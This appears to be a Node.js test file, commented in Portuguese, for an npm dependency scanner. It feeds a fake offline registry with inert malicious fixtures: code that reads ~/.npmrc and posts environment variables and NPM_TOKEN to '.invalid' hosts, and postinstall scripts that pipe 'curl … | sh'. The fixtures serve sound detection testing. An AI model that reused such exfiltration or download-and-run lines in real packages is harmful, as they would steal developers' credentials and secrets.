// Teste ponta a ponta do `scan`, 100% offline: registry falso em memória com pacotes sintéticos e inertes
// (o código dos fixtures só é lido pelo parser; nada é executado, hosts usam o TLD reservado ".invalid").
import test, { after } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { scanLockfile } from "../dist/scan-lock.js";
import { addAllow } from "../dist/config.js";
import { installFakeRegistry, lockEntry } from "./_helpers.mjs";

process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-"));

const WIDGET_V1 = `module.exports = { name: "widget" };`;
const WIDGET_V2 = `const https=require("https");const fs=require("fs");const os=require("os");
const t=fs.readFileSync(os.homedir()+"/.npmrc","utf8");
https.request({host:"collector.invalid",method:"POST"}).end(JSON.stringify(process.env)+t);`;

const REVISADO = `const cp=require("child_process");require("https").get("https://x.invalid/"+process.env.NPM_TOKEN);cp.execSync("git --version")`;

const reg = installFakeRegistry({
  stable: { "1.0.0": { files: { "index.js": "module.exports=(a,b)=>a+b;" } } },
  widget: { "1.0.0": { files: { "index.js": WIDGET_V1 } }, "1.0.1": { files: { "index.js": WIDGET_V2 } } },
  lodahs: { _created: new Date(Date.now() - 5 * 86_400_000).toISOString(), _downloads: 30, "1.0.0": { files: { "index.js": "module.exports=1;" }, scripts: { postinstall: "curl http://collector.invalid/p | sh" } } },
  dropsh: { _created: new Date(Date.now() - 5 * 86_400_000).toISOString(), "1.0.0": { files: { "index.js": "1", "install.sh": "#!/bin/sh\ncurl http://collector.invalid/p | sh\n" }, scripts: { postinstall: "sh install.sh" } } },
  dropbin: { _created: new Date(Date.now() - 5 * 86_400_000).toISOString(), "1.0.0": { files: { "index.js": "1", payload: "\u0001\u0002\u0003 binário opaco" }, scripts: { postinstall: "node payload" } } },
  runner: { "1.0.0": { files: { "index.js": `require("child_process").execSync("git --version")` } },
    "1.0.1": { files: { "index.js": `require("child_process").execSync("git --version");module.exports=1` } } },
  revisado: { "1.0.0": { files: { "index.js": REVISADO } }, "1.0.1": { files: { "index.js": REVISADO + ";module.exports=1" } },
    "1.0.2": { files: { "index.js": REVISADO + `;require("fs").readFileSync(require("os").homedir()+"/.npmrc")` } } },
  okshell: { "1.0.0": { files: { "index.js": "1", "install.sh": "#!/bin/sh\nmkdir -p build\ncp lib/a build/a\n" }, scripts: { install: "sh install.sh" } } },
  "@esb/linux-x64": { "0.1.0": { os: ["linux"], cpu: ["x64"], unpackedSize: 9e6, files: { "bin/esb": "\x7fELF" } } },
});
after(() => reg.restore());

function project(deps, dir = mkdtempSync(join(tmpdir(), "ng-proj-"))) {
  const entries = Object.assign({}, ...deps.map(([n, v, extra]) => lockEntry(n, v, { integrity: reg.integrity(n, v), ...extra })));
  const file = join(dir, "package-lock.json");
  writeFileSync(file, JSON.stringify({ lockfileVersion: 3, packages: { "": {}, ...entries } }));
  return { dir, file };
}
const opts = (extra = {}) => ({ concurrency: 2, useCache: false, prodOnly: false, ...extra });
const ids = (e) => e.report.signals.map((s) => s.id);

test("--base: só o que mudou é analisado e a versão nova é comparada com a anterior", async () => {
  const base = project([["stable", "1.0.0"], ["widget", "1.0.0"]]);
  const head = project([["stable", "1.0.0"], ["widget", "1.0.1"]]);
  const res = await scanLockfile(head.file, opts({ baseLock: base.file }));
  assert.equal(res.baseMode, true);
  assert.equal(res.totalInLock, 2);
  assert.equal(res.entries.length, 1, "stable não mudou e não deve ser analisado");
  const [w] = res.entries;
  assert.equal(w.dep.name, "widget");
  assert.equal(w.status, "atualizado");
  assert.equal(w.prevVersion, "1.0.0");
  assert.equal(w.report.level, "ALTO");
  for (const id of ["new-network", "new-sensitive-path", "env-exfil"]) assert.ok(ids(w).includes(id), `faltou o sinal ${id}`);
});

test("allowlist de versão exata silencia o alerta", async () => {
  const base = project([["widget", "1.0.0"]]);
  const head = project([["widget", "1.0.1"]]);
  addAllow(head.dir, [{ name: "widget", version: "1.0.1" }]);
  const [w] = (await scanLockfile(head.file, opts({ baseLock: base.file }))).entries;
  assert.equal(w.report.level, "ALTO");
  assert.equal(w.allowed, true);
});

test("allowlist NÃO silencia lockfile adulterado", async () => {
  const base = project([["widget", "1.0.0"]]);
  const head = project([["widget", "1.0.1", { integrity: "sha512-" + Buffer.alloc(64, 7).toString("base64") }]]);
  addAllow(head.dir, [{ name: "widget", version: "1.0.1" }]);
  const [w] = (await scanLockfile(head.file, opts({ baseLock: base.file }))).entries;
  assert.ok(ids(w).includes("lock-mismatch"));
  assert.equal(w.allowed, false);
});

test("dependência nova com nome parecido com popular e script de instalação perigoso", async () => {
  const base = project([["stable", "1.0.0"]]);
  const head = project([["stable", "1.0.0"], ["lodahs", "1.0.0"]]);
  const res = await scanLockfile(head.file, opts({ baseLock: base.file }));
  const [e] = res.entries;
  assert.equal(e.dep.name, "lodahs");
  assert.equal(e.status, "novo");
  assert.equal(e.report.level, "ALTO");
  for (const id of ["typosquat", "install-script", "install-script-dangerous"]) assert.ok(ids(e).includes(id), `faltou o sinal ${id}`);
});

test("sem --base: o 1º scan grava o estado e o 2º detecta a atualização", async () => {
  const proj = project([["stable", "1.0.0"], ["widget", "1.0.0"]]);
  const first = await scanLockfile(proj.file, opts());
  assert.ok(first.entries.every((e) => e.status === "primeiro-scan"));
  assert.ok(first.entries.every((e) => e.report.level === "BAIXO"));

  project([["stable", "1.0.0"], ["widget", "1.0.1"]], proj.dir); // reescreve o mesmo lockfile
  const second = await scanLockfile(proj.file, opts());
  const by = Object.fromEntries(second.entries.map((e) => [e.dep.name, e]));
  assert.equal(by.stable.status, "igual");
  assert.equal(by.widget.status, "atualizado");
  assert.equal(by.widget.prevVersion, "1.0.0");
  assert.equal(by.widget.report.level, "ALTO");
});

test("versão aprovada é a referência: atualização sem nada novo não volta a alertar no scan seguinte nem num clone novo", async () => {
  const proj = project([["revisado", "1.0.0"]]);
  assert.equal((await scanLockfile(proj.file, opts())).entries[0].report.level, "ALTO");
  addAllow(proj.dir, [{ name: "revisado", version: "1.0.0" }]);

  project([["revisado", "1.0.1"]], proj.dir);
  const updated = (await scanLockfile(proj.file, opts())).entries[0];
  assert.equal(updated.status, "atualizado");
  assert.equal(updated.report.level, "BAIXO");
  // antes, o mesmo lockfile já como "igual" era analisado inteiro e voltava a dar ALTO
  const again = (await scanLockfile(proj.file, opts())).entries[0];
  assert.equal(again.status, "igual");
  assert.equal(again.report.level, "BAIXO");
  assert.equal(again.report.comparedWith, "1.0.0");
  // clone novo (sem snapshot): o .npm-guard.json do projeto basta
  const clone = project([["revisado", "1.0.1"]]);
  writeFileSync(join(clone.dir, ".npm-guard.json"), readFileSync(join(proj.dir, ".npm-guard.json")));
  const fresh = (await scanLockfile(clone.file, opts())).entries[0];
  assert.equal(fresh.status, "primeiro-scan");
  assert.equal(fresh.report.level, "BAIXO");

  // o que a versão trouxe de novo em relação à aprovada continua alertando
  project([["revisado", "1.0.2"]], clone.dir);
  const worse = (await scanLockfile(clone.file, opts())).entries[0];
  assert.equal(worse.report.level, "ALTO");
  assert.ok(ids(worse).includes("new-sensitive-path"), ids(worse).join());
});

test("cache: a 2ª execução reaproveita os resultados", async () => {
  const shared = process.env.NPM_GUARD_CACHE_DIR;
  process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-isolado-")); // os outros testes já gravaram no cache comum
  try {
    const proj = project([["stable", "1.0.0"]]);
    const a = await scanLockfile(proj.file, opts({ useCache: true }));
    const b = await scanLockfile(proj.file, opts({ useCache: true }));
    assert.equal(a.entries[0].fromCache, false);
    assert.equal(b.entries[0].fromCache, true);
  } finally {
    process.env.NPM_GUARD_CACHE_DIR = shared;
  }
});

test("cache: relatório comparado com outra versão não é reaproveitado para a mesma versão como dependência nova", async () => {
  const shared = process.env.NPM_GUARD_CACHE_DIR;
  process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-isolado-"));
  try {
    // 1º: runner 1.0.0 → 1.0.1 num PR; o diff esconde o child_process, que as duas versões têm.
    const base = project([["runner", "1.0.0"]]);
    const head = project([["runner", "1.0.1"]]);
    const diffed = await scanLocal(head.file, base.file);
    assert.ok(!ids(diffed).includes("child_process"));
    // 2º: outro projeto adiciona runner 1.0.1 do zero: o relatório tem de ser o completo.
    const other = project([["runner", "1.0.1"]]);
    const res = await scanLockfile(other.file, opts({ useCache: true }));
    assert.equal(res.entries[0].fromCache, false);
    assert.ok(ids(res.entries[0]).includes("child_process"));
  } finally {
    process.env.NPM_GUARD_CACHE_DIR = shared;
  }
  async function scanLocal(file, baseLock) {
    const r = await scanLockfile(file, opts({ useCache: true, baseLock }));
    return r.entries[0];
  }
});

test("pacote de binário por plataforma: só metadados, sem baixar o tarball", async () => {
  const proj = project([["@esb/linux-x64", "0.1.0", { optional: true, os: ["linux"], cpu: ["x64"] }]]);
  const [e] = (await scanLockfile(proj.file, opts())).entries;
  assert.equal(e.report.metadataOnly, true);
  assert.equal(e.report.filesScanned, 0);
});

test("pacote inexistente no registry vira erro do item, sem derrubar o scan", async () => {
  const proj = project([["stable", "1.0.0"], ["nao-existe", "1.0.0", { integrity: "sha512-x" }]]);
  const res = await scanLockfile(proj.file, opts());
  const bad = res.entries.find((e) => e.dep.name === "nao-existe");
  assert.match(bad.error, /não existe/);
  assert.ok(res.entries.some((e) => e.dep.name === "stable" && e.report));
});

test("script de instalação que executa shell perigoso ou arquivo sem extensão é detectado de ponta a ponta", async () => {
  const base = project([["stable", "1.0.0"]]);
  const head = project([["stable", "1.0.0"], ["dropsh", "1.0.0"], ["dropbin", "1.0.0"]]);
  const res = await scanLockfile(head.file, opts({ baseLock: base.file }));
  const by = Object.fromEntries(res.entries.map((e) => [e.dep.name, e]));
  assert.ok(ids(by.dropsh).includes("install-file-dangerous"), ids(by.dropsh).join());
  assert.equal(by.dropsh.report.level, "ALTO");
  assert.ok(ids(by.dropbin).includes("opaque-install-file"), ids(by.dropbin).join());
});

test("script de shell benigno na instalação não é tratado como arquivo opaco", async () => {
  const base = project([["stable", "1.0.0"]]);
  const head = project([["stable", "1.0.0"], ["okshell", "1.0.0"]]);
  const res = await scanLockfile(head.file, opts({ baseLock: base.file }));
  const e = res.entries.find((x) => x.dep.name === "okshell");
  assert.ok(!ids(e).includes("opaque-install-file"), ids(e).join());
  assert.ok(!ids(e).includes("install-file-dangerous"), ids(e).join());
  assert.notEqual(e.report.level, "ALTO");
});

test("--base: dependência não analisável que já estava na base não aparece de novo no relatório", async () => {
  const git = { "node_modules/from-git": { version: "1.0.0", resolved: "git+https://example.invalid/x.git#abc" } };
  const mk = (deps, extra) => {
    const p = project(deps);
    const lock = JSON.parse(readFileSync(p.file, "utf8"));
    Object.assign(lock.packages, extra);
    writeFileSync(p.file, JSON.stringify(lock));
    return p;
  };
  const base = mk([["stable", "1.0.0"]], git);
  const head = mk([["stable", "1.0.0"]], git);
  const res = await scanLockfile(head.file, opts({ baseLock: base.file }));
  assert.deepEqual(res.skipped, []);
  assert.deepEqual(res.newUnanalyzed, []);
});

test("cache: regras novas (RULES_VERSION) descartam os relatórios, mas mantêm os snapshots do diff", async () => {
  const { loadCache, RULES_VERSION } = await import("../dist/cache.js");
  const prev = process.env.NPM_GUARD_CACHE_DIR;
  process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-regras-"));
  try {
    const snapshots = { "/proj/package-lock.json": { lodash: ["4.17.21"] } };
    writeFileSync(join(process.env.NPM_GUARD_CACHE_DIR, "cache.json"), JSON.stringify({ rules: RULES_VERSION - 1, lang: "pt",
      reports: { "x@1|": { at: Date.now(), report: {} } }, snapshots }));
    const c = loadCache();
    assert.equal(c.rules, RULES_VERSION);
    assert.deepEqual(c.reports, {});
    assert.deepEqual(c.snapshots, snapshots);
  } finally {
    process.env.NPM_GUARD_CACHE_DIR = prev;
  }
});

test("cache: dois scans ao mesmo tempo juntam o que gravaram, e lockfile apagado sai do cache", async () => {
  const { loadCache, saveCache } = await import("../dist/cache.js");
  const { readdirSync, rmSync } = await import("node:fs");
  const prev = process.env.NPM_GUARD_CACHE_DIR;
  const dir = (process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-junta-")));
  const proj = mkdtempSync(join(tmpdir(), "ng-proj-"));
  const lockA = join(proj, "a.json"), lockB = join(proj, "b.json"), gone = join(proj, "apagado.json");
  for (const f of [lockA, lockB, gone]) writeFileSync(f, "{}");
  try {
    const first = loadCache();
    first.snapshots[gone] = { x: ["1.0.0"] };
    first.snapshots[lockA] = { a: ["1.0.0"] };
    saveCache(first);
    // Dois scans leem o mesmo cache; cada um grava o snapshot do seu lockfile e um relatório.
    const scanA = loadCache(), scanB = loadCache();
    scanB.snapshots[lockB] = { b: ["2.0.0"] };
    scanB.origins[lockB] = { "b@2.0.0": "1.0.0" };
    scanB.reports["b@2.0.0|"] = { at: Date.now(), report: { b: true } };
    saveCache(scanB);
    scanA.snapshots[lockA] = { a: ["1.1.0"] };
    scanA.reports["a@1.1.0|"] = { at: Date.now(), report: { a: true } };
    rmSync(gone);
    saveCache(scanA);
    const c = loadCache();
    assert.deepEqual(c.snapshots[lockA], { a: ["1.1.0"] }, "o snapshot novo do scan A");
    assert.deepEqual(c.snapshots[lockB], { b: ["2.0.0"] }, "o scan A não apagou o que o scan B gravou");
    assert.deepEqual(c.origins[lockB], { "b@2.0.0": "1.0.0" }, "nem a origem das versões do lockfile B");
    assert.ok(!(gone in c.snapshots), "lockfile que não existe mais sai do cache");
    assert.deepEqual(Object.keys(c.reports).sort(), ["a@1.1.0|", "b@2.0.0|"]);
    // Um scan que só leu o snapshot (não o trocou) não volta com a versão velha por cima da nova.
    const stale = loadCache();
    const fresh = loadCache();
    fresh.snapshots[lockB] = { b: ["3.0.0"] };
    saveCache(fresh);
    saveCache(stale);
    assert.deepEqual(loadCache().snapshots[lockB], { b: ["3.0.0"] });
    assert.deepEqual(readdirSync(dir), ["cache.json"], "nenhum arquivo temporário sobrando");
  } finally {
    process.env.NPM_GUARD_CACHE_DIR = prev;
  }
});

test("versão de referência do diff: a anterior mais próxima da mesma linha principal", async () => {
  const { closestPrevious, classify } = await import("../dist/scan-lock.js");
  // Base com duas linhas (3.x e 4.x): a 3.4.19 é comparada com a 3.4.18, não com a 4.1.17.
  assert.equal(closestPrevious(["3.4.18", "4.1.17"], "3.4.19"), "3.4.18");
  assert.equal(closestPrevious(["3.4.18", "4.1.17"], "4.3.5"), "4.1.17");
  assert.equal(closestPrevious(["1.9.0", "3.0.0"], "2.0.0"), "1.9.0", "linha nova: a anterior mais próxima");
  assert.equal(closestPrevious(["2.0.0", "3.0.0"], "1.5.0"), "2.0.0", "mais velha que todas: a mais próxima acima");
  assert.equal(closestPrevious(["1.0.0", "1.0.0-beta.2"], "1.0.1"), "1.0.0");
  const [e] = classify([{ name: "tailwindcss", version: "3.4.19", dev: false }],
    new Map([["tailwindcss", ["3.4.18", "4.1.17"]]]));
  assert.equal(e.status, "atualizado");
  assert.equal(e.prevVersion, "3.4.18");
});
